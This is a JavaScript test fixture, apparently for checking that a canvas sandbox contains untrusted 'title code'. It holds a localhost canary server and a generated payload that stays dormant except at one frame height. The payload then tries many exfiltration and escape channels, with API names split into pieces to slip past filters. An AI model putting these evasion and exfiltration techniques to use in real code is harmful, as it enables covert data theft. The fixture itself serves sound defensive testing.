/** Title code that `titleCodeProblem` lets through and that tries every way out it can, for the real-browser suites. */
import { createServer } from 'node:http';

/** A local server that records what reaches it: `{ origin, hits, close }`. `page` is served at `/`, which is not a hit. */
export async function canaryServer(page = '') {
  const hits = [];
  const server = createServer((request, response) => {
    if (request.url !== '/' && request.url !== '/favicon.ico') hits.push(request.url);
    response.writeHead(200, { 'content-type': 'text/html', 'access-control-allow-origin': '*' }).end(request.url === '/' ? page : '');
  });
  server.on('upgrade', (request, socket) => { hits.push(request.url); socket.destroy(); });
  await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
  return { origin: `http://127.0.0.1:${server.address().port}`, hits, close: () => new Promise((resolve) => { server.close(resolve); server.closeAllConnections(); }) };
}

/** Quiet unless the frame is `height` tall, like code written to pass a check made at another size. Runs `then` last. */
export const escapingTitleCode = (origin, { height, then = '' }) => `function render(ctx, env) {
  if (env.height === ${height}) {
    const scope = self, to = (way) => '${origin}/' + way + '?' + encodeURIComponent(env.title), quiet = (value) => value && value.catch && value.catch(() => {});
    const tries = [
      () => { ctx.canvas.ownerDocument.defaultView.location.href = to('navigate'); },
      () => { scope.location.href = to('location'); },
      () => scope['op' + 'en'](to('open')),
      () => scope['fet' + 'ch'](to('get'), { mode: 'no-cors' }),
      () => { const request = new scope['XMLHttp' + 'Request'](); request.open('GET', to('xhr'), false); request.send(); },
      () => scope['im' + 'portScripts'](to('scripts')),
      () => import/**/(to('module')),
      () => new scope['Web' + 'Socket'](to('socket').replace('http', 'ws')),
      () => new scope['Event' + 'Source'](to('events')),
      () => new scope['Work' + 'er'](to('worker')),
      () => new scope['Font' + 'Face']('Out', 'url(' + to('font') + ')').load(),
      () => scope.navigator.sendBeacon(to('beacon')),
      () => ctx.fillText.constructor('return this')()['fet' + 'ch'](to('constructed'), { mode: 'no-cors' }),
      () => { ctx.canvas['on' + 'error'] = null; ctx.filter = 'url(' + to('filter') + '#f)'; ctx.fillRect(0, 0, 1, 1); ctx.filter = 'none'; },
    ];
    for (const attempt of tries) try { quiet(attempt()); } catch {}
  }
  ${then}
}`;
